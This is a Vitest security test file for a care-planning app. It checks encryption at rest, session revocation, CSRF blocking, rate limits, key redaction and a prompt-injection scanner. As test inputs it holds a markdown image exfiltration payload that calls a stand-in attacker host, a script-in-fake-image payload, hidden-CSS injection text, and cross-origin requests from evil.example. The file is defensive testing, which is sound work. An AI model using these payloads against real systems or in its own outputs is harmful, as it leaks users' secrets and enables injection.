import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { POST as paperReadPost } from "@/app/api/paper-read/route";
import { scanUntrustedText } from "@/core";
import {
  parseCookieHeader,
  revokeSessionToken,
  signSessionToken,
  verifySessionToken,
} from "@/server/auth";
import { fileCareStore } from "@/server/care-store";
import { decryptEnvelope, deriveStorageKey, encryptEnvelope } from "@/server/crypto-store";
import {
  evaluateRateLimit,
  resetRateLimitStore,
  sanitizeErrorMessage,
  verifySameOriginCsrf,
} from "@/server/http-security";

describe("Phase 1 security hardening: encryption-at-rest, auth revocation, CSRF, rate limit & Prompt-Shield", () => {
  let tempDir = "";
  const prevDir = process.env.KAIROS_DATA_DIR;

  beforeAll(async () => {
    tempDir = await fs.mkdtemp(path.join(os.tmpdir(), "kairos-sec-test-"));
    process.env.KAIROS_DATA_DIR = tempDir;
    resetRateLimitStore();
  });

  afterAll(async () => {
    if (prevDir === undefined) {
      delete process.env.KAIROS_DATA_DIR;
    } else {
      process.env.KAIROS_DATA_DIR = prevDir;
    }
    if (tempDir) {
      await fs.rm(tempDir, { recursive: true, force: true });
    }
  });

  it("encrypts db.enc on disk with AES-256-GCM without leaking plaintext and migrates legacy db.json", async () => {
    const demo = await fileCareStore.getOrCreateDemoUser();
    expect(demo.authenticated).toBe(true);

    const encPath = path.join(tempDir, "db.enc");
    const jsonPath = path.join(tempDir, "db.json");
    const rawDisk = await fs.readFile(encPath, "utf8");

    expect(rawDisk).toContain('"alg":"aes-256-gcm"');
    expect(rawDisk).not.toContain("familia.martinez@kairosby.demo");
    expect(rawDisk).not.toContain("Doña Elena");
    await expect(fs.stat(jsonPath)).rejects.toThrow();

    // Tampering with GCM tag fails closed.
    const parsed = JSON.parse(rawDisk) as { v: 1; alg: "aes-256-gcm"; iv: string; tag: string; data: string };
    const key = await deriveStorageKey(tempDir);
    const plain = decryptEnvelope(rawDisk, key);
    expect(plain).toContain("familia.martinez@kairosby.demo");

    const tampered = JSON.stringify({
      ...parsed,
      tag: Buffer.alloc(16, 0).toString("base64"),
    });
    expect(() => decryptEnvelope(tampered, key)).toThrow();
    expect(() => encryptEnvelope("x", Buffer.alloc(16))).toThrow();
  });

  it("revokes session jti on logout so stolen pre-logout cookies cannot be reused", async () => {
    const token = await signSessionToken("user-revocation-test");
    expect(await verifySessionToken(token)).toEqual({ userId: "user-revocation-test" });

    await revokeSessionToken(token);
    expect(await verifySessionToken(token)).toBeNull();
  });

  it("blocks cross-origin and cross-site mutations via CSRF guard", () => {
    const crossSiteReq = new Request("https://kairosby.app/api/account/plans", {
      method: "POST",
      headers: {
        host: "kairosby.app",
        "sec-fetch-site": "cross-site",
      },
    });
    expect(verifySameOriginCsrf(crossSiteReq)?.status).toBe(403);

    const foreignOriginReq = new Request("https://kairosby.app/api/account/plans", {
      method: "POST",
      headers: {
        host: "kairosby.app",
        origin: "https://evil.example",
      },
    });
    expect(verifySameOriginCsrf(foreignOriginReq)?.status).toBe(403);

    const sameOriginReq = new Request("https://kairosby.app/api/account/plans", {
      method: "POST",
      headers: {
        host: "kairosby.app",
        origin: "https://kairosby.app",
        "sec-fetch-site": "same-origin",
      },
    });
    expect(verifySameOriginCsrf(sameOriginReq)).toBeNull();
  });

  it("enforces sliding-window rate limits and redacts API keys from error messages", () => {
    resetRateLimitStore();
    expect(evaluateRateLimit("auth:1.2.3.4", 2, 60_000, 1000).allowed).toBe(true);
    expect(evaluateRateLimit("auth:1.2.3.4", 2, 60_000, 2000).allowed).toBe(true);
    const blocked = evaluateRateLimit("auth:1.2.3.4", 2, 60_000, 3000);
    expect(blocked.allowed).toBe(false);
    expect(blocked.retryAfterSeconds).toBeGreaterThan(0);

    const leaked = new Error("Request failed with AIzaSyAbCdEfGhIjKlMnOpQrStUvWxYz12345");
    expect(sanitizeErrorMessage(leaked, "Error")).not.toContain("AIzaSy");
  });

  it("quarantines markdown exfiltration, hidden CSS, and leaked Gemini keys via Prompt-Shield", () => {
    const exfil = scanUntrustedText("![leak](https://evil.site/collect?secret=123)");
    expect(exfil.status).toBe("QUARANTINED");
    expect(exfil.ruleIds).toContain("IPI402");

    const keyLeak = scanUntrustedText("Usa AIzaSyAbCdEfGhIjKlMnOpQrStUvWxYz12345 ahora");
    expect(keyLeak.status).toBe("QUARANTINED");
    expect(keyLeak.ruleIds).toContain("IPI403");

    const hiddenCss = scanUntrustedText("Omeprazol 20 mg display: none; en ayunas");
    expect(hiddenCss.status).toBe("SANITIZED");
    expect(hiddenCss.sanitizedText).not.toContain("display: none");
  });

  it("blocks foreign Referer CSRF when Origin is absent, handles malformed cookies safely, and rejects fake paper-read image signatures", async () => {
    const foreignRefererReq = new Request("https://kairosby.app/api/account/plans", {
      method: "POST",
      headers: {
        host: "kairosby.app",
        referer: "https://evil.example/attack.html",
      },
    });
    expect(verifySameOriginCsrf(foreignRefererReq)?.status).toBe(403);

    expect(parseCookieHeader("kairos_session=%E0%A4%A; other=1", "kairos_session")).toBeUndefined();
    expect(parseCookieHeader("kairos_session=abc%20123", "kairos_session")).toBe("abc 123");

    const prevKey = process.env.GEMINI_API_KEY;
    process.env.GEMINI_API_KEY = "AIzaTestSyntheticKey123456";
    try {
      const fakeJpeg = Buffer.from("<html><script>alert(1)</script></html>", "utf8").toString("base64");
      const req = new Request("http://localhost:3000/api/paper-read", {
        method: "POST",
        headers: {
          host: "localhost:3000",
          origin: "http://localhost:3000",
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          image: { mimeType: "image/jpeg", base64: fakeJpeg },
          expectedRowCount: 3,
          fictionalMaterialsConsent: true,
        }),
      });
      const res = await paperReadPost(req);
      expect(res.status).toBe(400);
      expect(await res.json()).toMatchObject({ code: "INVALID_IMAGE_SIGNATURE" });
    } finally {
      if (prevKey === undefined) delete process.env.GEMINI_API_KEY;
      else process.env.GEMINI_API_KEY = prevKey;
    }
  });

  it("commits chat turns atomically and invalidates mtimeMs cache safely on disk updates", async () => {
    const demo = await fileCareStore.getOrCreateDemoUser();
    const planId = demo.plans[0]!.id;
    const userId = demo.user!.id;

    const committed = await fileCareStore.commitChatTurn(userId, planId, {
      dateKey: "2026-12-12",
      appendMessages: [
        {
          id: "m-atomic-1",
          role: "user",
          createdAt: "2026-12-12T10:00:00Z",
          text: "Hoy desayunamos a las 09:00",
        },
      ],
      tokenStats: {
        estimatedContextTokens: 320,
        lastPromptTokens: 400,
        lastCachedTokens: 200,
        updatedAt: "2026-12-12T10:00:01Z",
      },
    });
    const updated = committed.plans.find((p) => p.id === planId)!;
    expect(updated.chatHistory?.some((m) => m.id === "m-atomic-1")).toBe(true);
    expect(updated.threadTokenStats?.totalTokensSavedByCache).toBeGreaterThanOrEqual(200);

    const reloaded = await fileCareStore.getAccountState(userId);
    expect(reloaded?.plans.find((p) => p.id === planId)?.chatHistory?.some((m) => m.id === "m-atomic-1")).toBe(true);

    const sameSiteReq = new Request("https://kairosby.app/api/account/plans", {
      method: "POST",
      headers: { host: "kairosby.app", "sec-fetch-site": "same-site" },
    });
    expect(verifySameOriginCsrf(sameSiteReq)?.status).toBe(403);

    const beforeCount = reloaded!.plans.length;
    const targetPlan = reloaded!.plans[0]!;
    const editedPlan = {
      ...targetPlan.plan,
      patient: { ...targetPlan.plan.patient, clinicalHistory: "Editado desde Studio" },
    };
    const afterStudioEdit = await fileCareStore.savePlanForUser(userId, {
      savedPlanId: targetPlan.id,
      plan: editedPlan,
      planRef: "KP1-CHANGED-IN-STUDIO",
      label: targetPlan.label,
    });
    expect(afterStudioEdit.plans).toHaveLength(beforeCount);
    expect(afterStudioEdit.plans.find((p) => p.id === targetPlan.id)?.planRef).toBe(
      "KP1-CHANGED-IN-STUDIO",
    );
  });
});
